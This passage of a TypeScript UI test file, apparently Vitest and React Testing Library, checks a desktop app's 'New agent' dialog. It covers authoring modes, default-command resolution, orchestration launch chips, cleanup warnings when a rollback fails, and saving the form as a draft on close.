  });

  /**
   * Scenario: the overview drops the dialog for its own reasons while an
   * orchestration launch is in flight, and the launch then fails with roles
   * it could not confirm stopped. The runtime has already filed that failure
   * under its global error — now the only copy of it — and the gone dialog
   * must leave it there rather than clear it.
   */
  it("leaves the runtime's global error alone when a start fails after the dialog is gone", async () => {
    const held = heldStart();
    const runtime = fakeRuntime({ runAction: held.runAction, newAgentOrchestrations: vi.fn(async (): Promise<NewAgentOrchestrations> => ({ kind: "project", path: "/home/dev/Alpha-project", displayPath: "/home/dev/Alpha-project", displayName: "Alpha-project", orchestrations: [{ name: "loop", displayName: "loop", default: true, roles: [{ name: "planner", displayName: "planner", start: true }] }] })) });
    const { unmount } = renderDialog(runtime);
    await currentPath("/home/dev");
    fireEvent.keyDown(directoryList(), { key: "Enter" });
    await currentPath("/home/dev/Alpha-project");
    fireEvent.keyDown(directoryList(), { key: "Enter" });
    fireEvent.click(await screen.findByTestId("new-agent-mode-orch:loop"));
    fireEvent.click(screen.getByTestId("new-agent-start"));
    await screen.findByTestId("new-agent-starting");

    unmount();
    await act(async () => held.settle().reject(new LaunchCleanupError("failed to start orchestration role builder: refused; cleanup could not confirm stop for 1 of 1", ["planner"])));

    expect(runtime.clearError).not.toHaveBeenCalled();
  });

  /** Scenario: the same, for a plain agent's start. */
  it("leaves the global error alone for a plain start that fails after the dialog is gone", async () => {
    const held = heldStart();
    const runtime = fakeRuntime({ runAction: held.runAction });
    const { unmount } = renderDialog(runtime);
    await reachForm();
    fireEvent.click(screen.getByTestId("new-agent-start"));
    await screen.findByTestId("new-agent-starting");

    unmount();
    await act(async () => held.settle().reject(new Error("deck refused")));

    expect(runtime.clearError).not.toHaveBeenCalled();
  });
});

describe("New agent dialog — authoring agents (PRD #1223 M7)", () => {
  const AUTHORING: NewAgentOptions = { ...DECK_OPTIONS, authoringKinds: ["schedule", "dispatcher"] };
  const optionsOf = (patch: Partial<Extract<NewAgentOptions, { kind: "deck" }>> = {}) => vi.fn(async (): Promise<NewAgentOptions> => ({ ...structuredClone(AUTHORING), ...patch } as NewAgentOptions));
  const modeLabels = () => within(screen.getByTestId("new-agent-modes")).getAllByRole("button").map((chip) => chip.textContent);

  /**
   * Scenario: reach the form on a daemon that lists both authoring kinds.
   * The Mode row offers No mode, schedule and dispatcher, in the TUI's order.
   */
  it("offers every authoring chip the daemon lists", async () => {
    const expected = ["No mode", "schedule", "dispatcher"];
    renderDialog(fakeRuntime({ newAgentOptions: optionsOf() }));
    await reachForm();

    await waitFor(() => expect(modeLabels()).toEqual(expected));
    expect(screen.getByTestId("new-agent-mode-none")).toHaveAttribute("aria-pressed", "true");
    expect(screen.queryByTestId("new-agent-authoring-withheld")).toBeNull();
  });

  /**
   * Scenario: two decks that cannot compose a seed. One predates the options
   * query altogether, the other answers it but lists no authoring kind. On
   * both the Mode row offers No mode alone, and the form says why the
   * authoring agents are missing.
   */
  it.each([
    ["an older deck", vi.fn(async (): Promise<NewAgentOptions> => ({ kind: "unsupported", desktopAgents: DECK_OPTIONS.kind === "deck" ? DECK_OPTIONS.agents : [] })), "does not report which authoring agents"],
    ["a daemon that composes no seed", optionsOf({ authoringKinds: [] }), "cannot compose authoring seeds"],
  ])("withholds every authoring chip on %s and says why", async (_case, newAgentOptions, reason) => {
    renderDialog(fakeRuntime({ newAgentOptions }));
    await reachForm();

    expect(await screen.findByTestId("new-agent-authoring-withheld")).toHaveTextContent(reason);
    expect(modeLabels()).toEqual(["No mode"]);
  });

  /**
   * Scenario: on a daemon with no configured default command, choose schedule
   * and leave Command blank. The start carries the authoring kind and
   * resolves the blank Command to `claude` — the TUI's fallback — rather than
   * sending none, which would start the daemon's default shell. The Command
   * field still shows what the user left there.
   */
  it("resolves a blank Command to claude for an authoring agent", async () => {
    const runtime = fakeRuntime({ newAgentOptions: optionsOf() });
    renderDialog(runtime);
    await reachForm();
    fireEvent.click(await screen.findByTestId("new-agent-mode-schedule"));
    expect(screen.getByTestId("new-agent-mode-schedule")).toHaveAttribute("aria-pressed", "true");
    expect(screen.getByTestId("new-agent-command")).toHaveAttribute("placeholder", "Empty starts claude");

    fireEvent.click(screen.getByTestId("new-agent-start"));

    await waitFor(() => expect(runtime.runAction).toHaveBeenCalledTimes(1));
    expect(runtime.runAction).toHaveBeenCalledWith({ type: "start_agent", deckId: LOCAL, cwd: "/home/dev/beta/leaf", command: "claude", displayName: "leaf", authoringKind: "schedule", runsIn: "local" });
    expect(screen.getByTestId("new-agent-command")).toHaveValue("");
  });

  /**
   * Scenario: choose `add a deck` on Mode with the Name untouched. The Name
   * reads `add a deck`, as the Add a deck button and `remote setup` name
   * that agent; going back to No mode restores the
   * folder's name, and starting from `add a deck` sends that name in the
   * directory chosen.
   */
  it("desktop/add-deck/008: names an add-a-deck agent as the other doors do", async () => {
    const runtime = fakeRuntime({ newAgentOptions: optionsOf({ authoringKinds: ["schedule", "dispatcher", "add-deck"] }) });
    renderDialog(runtime);
    await reachForm();
    fireEvent.click(await screen.findByTestId("new-agent-mode-add-deck"));
    expect(screen.getByTestId("new-agent-name")).toHaveValue("add a deck");
    fireEvent.click(screen.getByTestId("new-agent-mode-none"));
    expect(screen.getByTestId("new-agent-name")).toHaveValue("leaf");
    fireEvent.click(screen.getByTestId("new-agent-mode-add-deck"));

    fireEvent.click(screen.getByTestId("new-agent-start"));
    await waitFor(() => expect(runtime.runAction).toHaveBeenCalledTimes(1));
    expect(runtime.runAction).toHaveBeenCalledWith(expect.objectContaining({ cwd: "/home/dev/beta/leaf", displayName: "add a deck", authoringKind: "add-deck" }));
  });

  /**
   * Scenario: on a daemon whose host configures `default_command`, clear the
   * prefilled Command, move to dispatcher with the Right arrow and start. The
   * blank Command resolves to the configured command, trimmed; a typed
   * command, by contrast, is sent as it stands.
   */
  it("resolves a blank Command to the daemon's default command, and sends a typed one as it is", async () => {
    const runtime = fakeRuntime({ newAgentOptions: optionsOf({ defaultCommand: "  opencode --model mini  " }) });
    renderDialog(runtime);
    await reachForm();
    await waitFor(() => expect(screen.getByTestId("new-agent-command")).toHaveValue("  opencode --model mini  "));
    fireEvent.change(screen.getByTestId("new-agent-command"), { target: { value: "" } });
    const none = await screen.findByTestId("new-agent-mode-none");
    fireEvent.keyDown(none, { key: "ArrowRight" });
    fireEvent.keyDown(screen.getByTestId("new-agent-mode-schedule"), { key: "ArrowRight" });
    expect(screen.getByTestId("new-agent-mode-dispatcher")).toHaveAttribute("aria-pressed", "true");
    expect(screen.getByTestId("new-agent-mode-dispatcher")).toHaveFocus();

    fireEvent.click(screen.getByTestId("new-agent-start"));
    await waitFor(() => expect(runtime.runAction).toHaveBeenCalledTimes(1));
    expect(runtime.runAction).toHaveBeenLastCalledWith(expect.objectContaining({ command: "opencode --model mini", authoringKind: "dispatcher" }));

    // Left wraps back past No mode onto the last chip; a typed command is sent verbatim.
    const typed = fakeRuntime({ newAgentOptions: optionsOf() });
    cleanupAndRender(typed);
    await reachForm();
    fireEvent.keyDown(await screen.findByTestId("new-agent-mode-none"), { key: "ArrowLeft" });
    expect(screen.getByTestId("new-agent-mode-dispatcher")).toHaveAttribute("aria-pressed", "true");
    fireEvent.keyDown(screen.getByTestId("new-agent-mode-dispatcher"), { key: "ArrowLeft" });
    expect(screen.getByTestId("new-agent-mode-schedule")).toHaveAttribute("aria-pressed", "true");
    fireEvent.change(screen.getByTestId("new-agent-command"), { target: { value: "codex --full-auto" } });
    fireEvent.click(screen.getByTestId("new-agent-start"));
    await waitFor(() => expect(typed.runAction).toHaveBeenCalledTimes(1));
    expect(typed.runAction).toHaveBeenCalledWith(expect.objectContaining({ command: "codex --full-auto", authoringKind: "schedule" }));
  });

  /**
   * Scenario: the daemon refuses the authoring start — here as an older deck
   * that cannot compose the seed would. The dialog stays open on the form with
   * the refusal inline, and the Mode, Name and Command are all as they were,
   * so Start can be pressed again.
   */
  it("keeps the dialog open with the refusal inline and every value kept", async () => {
    const runtime = fakeRuntime({
      newAgentOptions: optionsOf(),
      runAction: vi.fn(async () => { throw new Error("This deck cannot start a `schedule` agent: it predates daemon-composed authoring seeds. Nothing was started."); }),
    });
    const { onClose } = renderDialog(runtime);
    await reachForm();
    fireEvent.click(await screen.findByTestId("new-agent-mode-schedule"));
    fireEvent.change(screen.getByTestId("new-agent-name"), { target: { value: "nightly" } });
    fireEvent.change(screen.getByTestId("new-agent-command"), { target: { value: "claude --model haiku" } });

    fireEvent.click(screen.getByTestId("new-agent-start"));

    expect(await screen.findByTestId("new-agent-error")).toHaveTextContent("cannot start a `schedule` agent");
    expect(screen.getByTestId("new-agent-mode-schedule")).toHaveAttribute("aria-pressed", "true");
    expect(screen.getByTestId("new-agent-name")).toHaveValue("nightly");
    expect(screen.getByTestId("new-agent-command")).toHaveValue("claude --model haiku");
    expect(screen.getByTestId("new-agent-start")).toBeEnabled();
    expect(onClose).not.toHaveBeenCalled();
  });

  /**
   * Scenario: an authoring start the daemon accepts. The pane opens only once
   * the target deck's fleet entry lists the new agent — the same wait a plain
   * agent gets.
   */
  it("opens the authoring agent's pane once the daemon lists it", async () => {
    const runtime = fakeRuntime({ newAgentOptions: optionsOf() });
    const { onAppeared, rerenderWith } = renderDialog(runtime);
    await reachForm();
    fireEvent.click(await screen.findByTestId("new-agent-mode-dispatcher"));
    fireEvent.click(screen.getByTestId("new-agent-start"));
    expect(await screen.findByTestId("new-agent-waiting")).toBeVisible();

    rerenderWith({ ...runtime, fleet: [deck(LOCAL, { deckKind: "local" }, [createFixtureStartedAgent({ id: "7", daemonId: LOCAL })]), runtime.fleet[1]] });

    await waitFor(() => expect(onAppeared).toHaveBeenCalledWith({ deckId: LOCAL, agentId: "7" }));
  });

  /**
   * Scenario: choose schedule, type Pi's command, then go up in the browser
   * and use that directory instead. The Mode goes back to No mode, as every
   * fresh TUI form does, and the Name follows the new directory — while
   * Command, which hangs off the daemon rather than the directory, stays.
   */
  it("re-derives Mode and Name from a newly confirmed directory, keeping Command", async () => {
    renderDialog(fakeRuntime({ newAgentOptions: optionsOf() }));
    await reachForm();
    fireEvent.click(await screen.findByTestId("new-agent-mode-schedule"));
    fireEvent.change(screen.getByTestId("new-agent-command"), { target: { value: "pi --thinking" } });

    fireEvent.keyDown(directoryList(), { key: "h" });
    await currentPath("/home/dev/beta");
    fireEvent.click(screen.getByTestId("new-agent-use-directory"));

    await waitFor(() => expect(screen.getByTestId("new-agent-mode-none")).toHaveAttribute("aria-pressed", "true"));
    expect(screen.getByTestId("new-agent-mode-schedule")).toHaveAttribute("aria-pressed", "false");
    expect(screen.getByTestId("new-agent-dir")).toHaveTextContent("/home/dev/beta");
    expect(screen.getByTestId("new-agent-name")).toHaveValue("beta");
    expect(screen.getByTestId("new-agent-command")).toHaveValue("pi --thinking");
  });
});

describe("New agent dialog — orchestrations (PRD #1223 M6)", () => {
  const PROJECT = "/home/dev/Alpha-project";
  const PROJECT_ORCHESTRATIONS: NewAgentOrchestrations = {
    kind: "project",
    path: PROJECT,
    displayPath: PROJECT,
    displayName: "Alpha-project",
    configRevision: "rev-1",
    orchestrations: [
      {
        name: "loop",
        displayName: "loop",
        default: true,
        roles: [
          { name: "planner", displayName: "planner", start: true },
          { name: "builder", displayName: "builder", start: false },
        ],
      },
    ],
  };
  const orchestrationsOf = (answer: NewAgentOrchestrations = PROJECT_ORCHESTRATIONS) =>
    vi.fn(async (_deckId: string, _path: string): Promise<NewAgentOrchestrations> => structuredClone(answer));

  /** A live orchestration role on a daemon, carrying `title` (or none) and running in `cwd`. */
  function orchestrationRole(id: string, daemonId: string, title: string | undefined, name = "loop", cwd?: string): AgentSession {
    return {
      ...createFixtureStartedAgent({ id, daemonId }),
      tab: { kind: "orchestration", name, displayTitle: title, roleName: "planner", roleIndex: 0, isStartRole: true, cwd, orchestrationId: `run-${id}` },
      inOrchestration: true,
      isStartRole: true,
    };
  }

  /** With the only eligible deck chosen on open, enter the project directory — the first entry — and use it. */
  async function reachProjectForm() {
    await currentPath("/home/dev");
    fireEvent.keyDown(directoryList(), { key: "Enter" });
    await currentPath(PROJECT);
    fireEvent.keyDown(directoryList(), { key: "Enter" });
    await waitFor(() => expect(screen.getByTestId("new-agent-name")).toBeEnabled());
  }

  const chip = () => screen.findByTestId("new-agent-mode-orch:loop");

  /**
   * Scenario: browse into a directory the listing marks as a project and use
   * it. The CHOSEN deck is asked for that directory's orchestrations, and the
   * Mode row offers `Orch: loop` right after No mode, as the TUI's cycler
   * does.
   */
  it("offers one chip per orchestration of a project directory, asked of the chosen deck", async () => {
    const runtime = fakeRuntime({ newAgentOrchestrations: orchestrationsOf() });
    renderDialog(runtime);
    await reachProjectForm();

    expect(await chip()).toHaveTextContent("Orch: loop");
    expect(runtime.newAgentOrchestrations).toHaveBeenCalledWith(LOCAL, PROJECT);
    const modes = within(screen.getByTestId("new-agent-modes")).getAllByRole("button").map((button) => button.getAttribute("data-mode"));
    expect(modes.slice(0, 2)).toEqual(["none", "orch:loop"]);
  });

  /**
   * Scenario: use a directory the listing marked as NOT a project. The deck is
   * not asked for orchestrations at all, and no orchestration chip appears.
   */
  it("asks nothing for a directory the listing marked as no project", async () => {
    const runtime = fakeRuntime({ newAgentOrchestrations: orchestrationsOf() });
    renderDialog(runtime);
    await reachForm();

    expect(runtime.newAgentOrchestrations).not.toHaveBeenCalled();
    expect(screen.queryByTestId("new-agent-mode-orch:loop")).toBeNull();
  });

  /**
   * Scenario: two decks expose the SAME path, and only the second holds a
   * project there. Browse to it on the first deck — no orchestrations asked,
   * the listing marked it as no project — then switch to a daemon whose HOME is
   * that path, so nothing re-lists it. The second deck is still asked, and its
   * modes appear. The markers come from a daemon's own listings, so carrying
   * them across a daemon switch hid modes the user does have (Qodo on PR #1235).
   */
  it("re-asks for orchestrations after a daemon switch, rather than trusting the old deck's marker", async () => {
    const SHARED = "/home/dev/shared";
    const listing = (path: string, entries: { path: string; displayName: string; isProject: boolean }[], parent?: string) =>
      ({ kind: "listing", path, displayPath: path, parent, entries, truncated: false }) as DeckDirectoryListing;
    const runtime = fakeRuntime({
      fleet: [deck(LOCAL, { deckKind: "local" }), deck(REMOTE)],
      // The REMOTE deck's home IS the shared path, so choosing it there never
      // re-lists its parent and never re-marks it.
      listDirectories: vi.fn(async (deckId: string, path?: string): Promise<DeckDirectoryListing> =>
        path === SHARED || (path === undefined && deckId === REMOTE)
          ? listing(SHARED, [], "/home/dev")
          : listing("/home/dev", [{ path: SHARED, displayName: "shared", isProject: false }])),
      newAgentOrchestrations: orchestrationsOf(),
    });
    renderDialog(runtime, { initialDeckId: LOCAL });

    await currentPath("/home/dev");
    fireEvent.keyDown(directoryList(), { key: "Enter" });
    await currentPath(SHARED);
    fireEvent.keyDown(directoryList(), { key: " " });
    await waitFor(() => expect(screen.getByTestId("new-agent-name")).toBeEnabled());
    expect(runtime.newAgentOrchestrations).not.toHaveBeenCalled();

    fireEvent.click(deckList().querySelector(`[data-deck-id="${REMOTE}"]`)!);
    await currentPath(SHARED);
    fireEvent.keyDown(directoryList(), { key: " " });
    await waitFor(() => expect(screen.getByTestId("new-agent-name")).toBeEnabled());

    expect(runtime.newAgentOrchestrations).toHaveBeenCalledWith(REMOTE, SHARED);
    expect(await chip()).toHaveTextContent("Orch: loop");
  });

  /**
   * Scenario: the chosen deck cannot launch an orchestration from this flow —
   * it lacks the project verbs or cannot start a role with its configured
   * command. No chip is offered and the daemon's own reason is shown instead.
   */
  it("withholds the chips with the daemon's reason", async () => {
    const reason = "This deck cannot start orchestration roles with their configured commands, so its orchestrations are not offered here.";
    renderDialog(fakeRuntime({ newAgentOrchestrations: orchestrationsOf({ kind: "unsupported", reason }) }));
    await reachProjectForm();

    expect(await screen.findByTestId("new-agent-orchestrations-withheld")).toHaveTextContent(reason);
    expect(screen.queryByTestId("new-agent-mode-orch:loop")).toBeNull();
  });

  /**
   * Scenario: the chosen deck already runs `Alpha-project-orchestrator-1`, and
   * ANOTHER deck runs `Alpha-project-orchestrator-2`. Selecting the chip with
   * an untouched Name prefills `Alpha-project-orchestrator-2` — the other
   * deck's titles do not count — and hides Command; No mode restores the
   * basename and Command. Once the Name is typed in, selecting the chip no
   * longer replaces it.
   */
  it("prefills the next free name against the chosen deck's live titles and hides Command", async () => {
    const runtime = fakeRuntime({
      newAgentOrchestrations: orchestrationsOf(),
      fleet: [
        deck(LOCAL, { deckKind: "local" }, [orchestrationRole("3", LOCAL, "Alpha-project-orchestrator-1")]),
        deck(REMOTE, { status: "disconnected" }, [orchestrationRole("4", REMOTE, "Alpha-project-orchestrator-2")]),
      ],
    });
    renderDialog(runtime);
    await reachProjectForm();
    expect(screen.getByTestId("new-agent-name")).toHaveValue("Alpha-project");

    fireEvent.click(await chip());
    expect(screen.getByTestId("new-agent-name")).toHaveValue("Alpha-project-orchestrator-2");
    expect(screen.queryByTestId("new-agent-command")).toBeNull();
    expect(screen.getByTestId("new-agent-start")).toHaveTextContent("Activate orchestration");

    fireEvent.click(screen.getByTestId("new-agent-mode-none"));
    expect(screen.getByTestId("new-agent-name")).toHaveValue("Alpha-project");
    expect(screen.getByTestId("new-agent-command")).toBeVisible();

    fireEvent.change(screen.getByTestId("new-agent-name"), { target: { value: "my-run" } });
    fireEvent.click(await chip());
    expect(screen.getByTestId("new-agent-name")).toHaveValue("my-run");
  });

  /**
   * Scenario: the chosen deck runs an orchestration titled `taken-run`, and
   * another whose title is its bare name `loop`. Typing `taken-run` refuses
   * the start inline with Start disabled; an empty Name — whose run would
   * take the orchestration's own name, `loop` — is refused the same way; any
   * other Name clears the refusal. Nothing is sent while it stands.
   */
  it("refuses a Name that is a live orchestration's title on that daemon", async () => {
    const runtime = fakeRuntime({
      newAgentOrchestrations: orchestrationsOf(),
      fleet: [
        deck(LOCAL, { deckKind: "local" }, [orchestrationRole("3", LOCAL, "taken-run"), orchestrationRole("5", LOCAL, undefined, "loop")]),
        deck(REMOTE, { status: "disconnected" }),
      ],
    });
    renderDialog(runtime);
    await reachProjectForm();
    fireEvent.click(await chip());

    fireEvent.change(screen.getByTestId("new-agent-name"), { target: { value: "taken-run" } });
    expect(screen.getByTestId("new-agent-title-taken")).toHaveTextContent("already in use by a live orchestration");
    expect(screen.getByTestId("new-agent-start")).toBeDisabled();
    fireEvent.submit(screen.getByTestId("new-agent-form"));

    fireEvent.change(screen.getByTestId("new-agent-name"), { target: { value: "" } });
    expect(screen.getByTestId("new-agent-title-taken")).toBeVisible();

    fireEvent.change(screen.getByTestId("new-agent-name"), { target: { value: "fresh-run" } });
    expect(screen.queryByTestId("new-agent-title-taken")).toBeNull();
    expect(screen.getByTestId("new-agent-start")).toBeEnabled();
    expect(runtime.runAction).not.toHaveBeenCalled();
  });

  /**
   * Scenario: launch the orchestration. One `start_orchestration` goes to the
   * captured deck with the daemon's own project path and orchestration name,
   * the Name as the run's title, the resolved config revision, and no command
   * or task. Once that daemon lists the START role the reply named, its pane is
   * opened.
   */
  it("launches on the captured deck and opens the start role's pane once it is listed", async () => {
    const runtime = fakeRuntime({ newAgentOrchestrations: orchestrationsOf(), runAction: vi.fn(async () => ({ ok: true, agentId: "12" })) });
    const { onAppeared, rerenderWith } = renderDialog(runtime);
    await reachProjectForm();
    fireEvent.click(await chip());

    fireEvent.click(screen.getByTestId("new-agent-start"));

    expect(await screen.findByTestId("new-agent-waiting")).toBeVisible();
    expect(runtime.runAction).toHaveBeenCalledWith({
      type: "start_orchestration",
      deckId: LOCAL,
      path: PROJECT,
      orchestration: "loop",
      displayTitle: "Alpha-project-orchestrator-1",
      configRevision: "rev-1",
    });
    expect(onAppeared).not.toHaveBeenCalled();

    rerenderWith({ ...runtime, fleet: [deck(LOCAL, { deckKind: "local" }, [orchestrationRole("12", LOCAL, "Alpha-project-orchestrator-1")]), runtime.fleet[1]] });

    await waitFor(() => expect(onAppeared).toHaveBeenCalledWith({ deckId: LOCAL, agentId: "12" }));
  });

  /**
   * Scenario: a later role is refused mid-launch. The deck's refusal — which
   * names the role that failed and the roles that had started — is shown
   * inline, the dialog stays open, and the chip and the Name are kept.
   */
  it("keeps the dialog open with a partial failure inline", async () => {
    const refusal = "failed to start orchestration role builder: start-prepared-agent failed; roles already started: planner; stopped 1 already-started role(s)";
    const runtime = fakeRuntime({ newAgentOrchestrations: orchestrationsOf(), runAction: vi.fn(async () => { throw new Error(refusal); }) });
    const { onClose } = renderDialog(runtime);
    await reachProjectForm();
    fireEvent.click(await chip());
    fireEvent.change(screen.getByTestId("new-agent-name"), { target: { value: "nightly-run" } });

    fireEvent.click(screen.getByTestId("new-agent-start"));

    expect(await screen.findByTestId("new-agent-error")).toHaveTextContent("roles already started: planner");
    expect(screen.getByTestId("new-agent-mode-orch:loop")).toHaveAttribute("aria-pressed", "true");
    expect(screen.getByTestId("new-agent-name")).toHaveValue("nightly-run");
    expect(screen.getByTestId("new-agent-start")).toBeEnabled();
    expect(onClose).not.toHaveBeenCalled();
    expect(runtime.clearError).toHaveBeenCalled();
  });

  /**
   * Scenario (PRD #1223 audit F2): the project defines `loop` twice and
   * `solo` once. The two `loop` chips are shown disabled, with a reason that
   * says to rename one, and neither a click nor the arrow keys can select
   * one; `solo` can be chosen and is what the launch sends. No
   * `start_orchestration` ever names `loop`.
   */
  it("shows namesake orchestrations disabled with the reason and never launches one", async () => {
    const orchestration = (name: string, start: string) => ({ name, displayName: name, default: false, roles: [{ name: start, displayName: start, start: true }] });
    const runtime = fakeRuntime({
      newAgentOrchestrations: orchestrationsOf({ ...PROJECT_ORCHESTRATIONS, orchestrations: [orchestration("loop", "planner"), orchestration("solo", "worker"), orchestration("loop", "reviewer")] }),
      runAction: vi.fn(async () => ({ ok: true, agentId: "21" })),
    });
    renderDialog(runtime);
    await reachProjectForm();

    const namesakes = await screen.findAllByTestId(/^new-agent-mode-ambiguous-/);
    expect(namesakes).toHaveLength(2);
    for (const namesake of namesakes) {
      expect(namesake).toBeDisabled();
      expect(namesake).toHaveTextContent("Orch: loop");
      expect(namesake).toHaveAttribute("title", "This project defines more than one orchestration named loop; rename one to activate it here.");
      fireEvent.click(namesake);
    }
    expect(screen.getAllByTestId("new-agent-orchestration-ambiguous")).toHaveLength(1);
    expect(screen.getByTestId("new-agent-orchestration-ambiguous")).toHaveTextContent("rename one to activate it here");
    expect(screen.queryByTestId("new-agent-mode-orch:loop")).toBeNull();
    expect(screen.getByTestId("new-agent-mode-none")).toHaveAttribute("aria-pressed", "true");

    // Right from `No mode` lands on `solo` — the arrow keys skip the namesakes — and a second Right wraps back.
    fireEvent.keyDown(screen.getByTestId("new-agent-modes"), { key: "ArrowRight" });
    expect(screen.getByTestId("new-agent-mode-orch:solo")).toHaveAttribute("aria-pressed", "true");
    fireEvent.keyDown(screen.getByTestId("new-agent-modes"), { key: "ArrowRight" });
    expect(screen.getByTestId("new-agent-mode-none")).toHaveAttribute("aria-pressed", "true");
    fireEvent.keyDown(screen.getByTestId("new-agent-modes"), { key: "ArrowRight" });

    fireEvent.click(screen.getByTestId("new-agent-start"));

    await screen.findByTestId("new-agent-waiting");
    expect(runtime.runAction).toHaveBeenCalledTimes(1);
    expect(runtime.runAction).toHaveBeenCalledWith(expect.objectContaining({ type: "start_orchestration", orchestration: "solo" }));
  });

  /**
   * Scenario (PRD #1223 audit F6): a launch of roles with 128-character names
   * fails, and its rollback could not confirm two of them stopped. The crate's
   * sentence names every started role before it gets to the cleanup, so the
   * 240-character copy cuts that part off; the dialog shows the warning on its
   * own, ABOVE the clamped sentence, from the roles the crate sent as data —
   * and more of the sentence stays readable behind "Detail".
   */
  /** Scenario: Shows a cleanup warning ahead of the clamped error, and the full sentence on demand. */
  it("shows a cleanup warning ahead of the clamped error, and the full sentence on demand", async () => {
    const long = (prefix: string) => `${prefix}${"x".repeat(128 - prefix.length)}`;
    const [planner, builder, reviewer] = [long("planner-"), long("builder-"), long("reviewer-")];
    const refusal = `failed to start orchestration role tester: refused; roles already started: ${planner}, ${builder}, ${reviewer}; cleanup could not confirm stop for 2 of 3 already-started role(s): ${reviewer} (agent-2: the daemon did not answer the stop within 15s), ${planner} (agent-0: stop refused)`;
    const runtime = fakeRuntime({
      newAgentOrchestrations: orchestrationsOf(),
      runAction: vi.fn(async () => { throw new LaunchCleanupError(refusal, [reviewer, planner]); }),
    });
    renderDialog(runtime);
    await reachProjectForm();
    fireEvent.click(await chip());

    fireEvent.click(screen.getByTestId("new-agent-start"));

    const warning = await screen.findByTestId("new-agent-cleanup-warning");
    const error = screen.getByTestId("new-agent-error");
    expect(warning).toHaveTextContent("2 roles may still be running on this daemon");
    expect(warning).toHaveTextContent("reviewer-");
    expect(warning.compareDocumentPosition(error) & Node.DOCUMENT_POSITION_FOLLOWING).toBeTruthy();
    expect(error.textContent).not.toContain("cleanup could not confirm");
    const detail = screen.getByTestId("new-agent-error-detail");
    expect(detail).toHaveTextContent("cleanup could not confirm stop for 2 of 3 already-started role(s)");
    expect(detail).toHaveTextContent("agent-0: stop refused");
  });

  /**
   * Scenario (PRD #1223 audit V3): the project's roles are named after the
   * crate's "deck left the fleet" refusal, which the crate interpolates into
   * the launch's failure sentence. That sentence must not be classified as
   * deck loss: the flow would clear the form, the daemon field renders prose
   * only, and the roles that may still be running would be dropped on the way.
   */
  /** Scenario: Keeps the cleanup warning when a role name quotes the daemon-gone refusal. */
  it("keeps the cleanup warning when a role name quotes the daemon-gone refusal", async () => {
    const hostile = "that daemon is not one this app is observing";
    const refusal = `failed to start orchestration role builder: refused; roles already started: ${hostile}; cleanup could not confirm stop for 1 of 1 already-started role(s): ${hostile} (agent-0: stop refused)`;
    const runtime = fakeRuntime({
      newAgentOrchestrations: orchestrationsOf(),
      runAction: vi.fn(async () => { throw new LaunchCleanupError(refusal, [hostile]); }),
    });
    renderDialog(runtime);
    await reachProjectForm();
    fireEvent.click(await chip());

    fireEvent.click(screen.getByTestId("new-agent-start"));

    const warning = await screen.findByTestId("new-agent-cleanup-warning");
    expect(warning).toHaveTextContent("1 role may still be running on this daemon");
    expect(warning).toHaveTextContent(hostile);
    // The failure stays beside the values — not cleared back to the daemon
    // field, which would have said the daemon had left.
    expect(screen.getByTestId("new-agent-error")).toHaveTextContent("failed to start orchestration role builder");
    expect(screen.queryByTestId("new-agent-deck-notice")).toBeNull();
    expect(screen.getByTestId("new-agent-dir")).toHaveTextContent(PROJECT);
  });

  /**
   * Scenario (PRD #1223 audit V7): a launch of a large orchestration fails and
   * its rollback cannot confirm twelve roles stopped. The alert names the first
   * eight, each as its own list entry, and COUNTS the rest — the joined,
   * once-clamped sentence it replaced dropped the later identities with nothing
   * saying it had.
   */
  /** Scenario: Lists the unconfirmed roles and counts the ones past the cap. */
  it("lists the unconfirmed roles and counts the ones past the cap", async () => {
    const stops = Array.from({ length: 12 }, (_, index) => `role-${index}`);
    const runtime = fakeRuntime({
      newAgentOrchestrations: orchestrationsOf(),
      runAction: vi.fn(async () => { throw new LaunchCleanupError("failed to start orchestration role tester: refused", stops); }),
    });
    renderDialog(runtime);
    await reachProjectForm();
    fireEvent.click(await chip());

    fireEvent.click(screen.getByTestId("new-agent-start"));

    const warning = await screen.findByTestId("new-agent-cleanup-warning");
    expect(warning).toHaveTextContent("12 roles may still be running on this daemon");
    expect(within(warning).getAllByRole("listitem").map((item) => item.textContent)).toEqual(stops.slice(0, 8));
    expect(screen.getByTestId("new-agent-cleanup-warning-overflow")).toHaveTextContent("…and 4 more");
  });

  /**
   * Scenario (PRD #1223 audit F6): a failure whose rollback was confirmed is
   * a plain rejection, and a short one — so there is no warning and no "Full
   * detail" to open.
   */
  it("shows no cleanup warning or detail view for a short failure the rollback confirmed", async () => {
    const runtime = fakeRuntime({ newAgentOrchestrations: orchestrationsOf(), runAction: vi.fn(async () => { throw new Error("failed to start orchestration role builder: refused; stopped 1 already-started role(s)"); }) });
    renderDialog(runtime);
    await reachProjectForm();
    fireEvent.click(await chip());

    fireEvent.click(screen.getByTestId("new-agent-start"));

    expect(await screen.findByTestId("new-agent-error")).toHaveTextContent("stopped 1 already-started role(s)");
    expect(screen.queryByTestId("new-agent-cleanup-warning")).toBeNull();
    expect(screen.queryByTestId("new-agent-error-detail")).toBeNull();
  });
});

/** Unmount whatever is rendered and render the dialog afresh over `runtime`. */
function cleanupAndRender(runtime: FakeRuntime) {
  cleanup();
  return renderDialog(runtime);
}

describe("New agent dialog — a draft that survives a close (issue 1247)", () => {
  const LEAF = { path: "/home/dev/beta/leaf", displayPath: "/home/dev/beta/leaf" };
  /** A draft on the local deck, with `leaf` chosen and both fields edited. */
  const saved = (patch: Partial<NewAgentDraft> = {}): NewAgentDraft => ({
    deckId: LOCAL,
    deckName: "Local daemon",
    browsing: LEAF.path,
    directory: LEAF,
    mode: "none",
    name: "mine",
    nameTouched: true,
    command: "pi --fast",
    commandTouched: true,
    ...patch,
  });
  const restored = () => screen.queryByTestId("new-agent-restored");
  const pressedMode = () => screen.getByTestId("new-agent-modes").querySelector("[aria-pressed='true']")?.getAttribute("data-mode");

  const CLOSES: Record<string, () => void> = {
    Escape: () => fireEvent.keyDown(screen.getByTestId("new-agent-dialog"), { key: "Escape" }),
    "a backdrop click": () => fireEvent.mouseDown(screen.getByTestId("new-agent-backdrop")),
    "the close button": () => fireEvent.click(screen.getByRole("button", { name: "Close new agent" })),
    "the browser's q": () => fireEvent.keyDown(directoryList(), { key: "q" }),
  };

  /**
   * Scenario: choose a directory, type a Name, edit the Command, then close
   * the dialog by each route it has. Every one hands the form back as a draft
   * — its deck, the directory, and both edits marked as edits — instead of
   * closing with nothing, which is what threw a filled form away.
   */
  it.each(Object.keys(CLOSES))("hands the form back as a draft when closed by %s", async (route) => {
    const { onClose } = renderDialog(fakeRuntime());
    await reachForm();
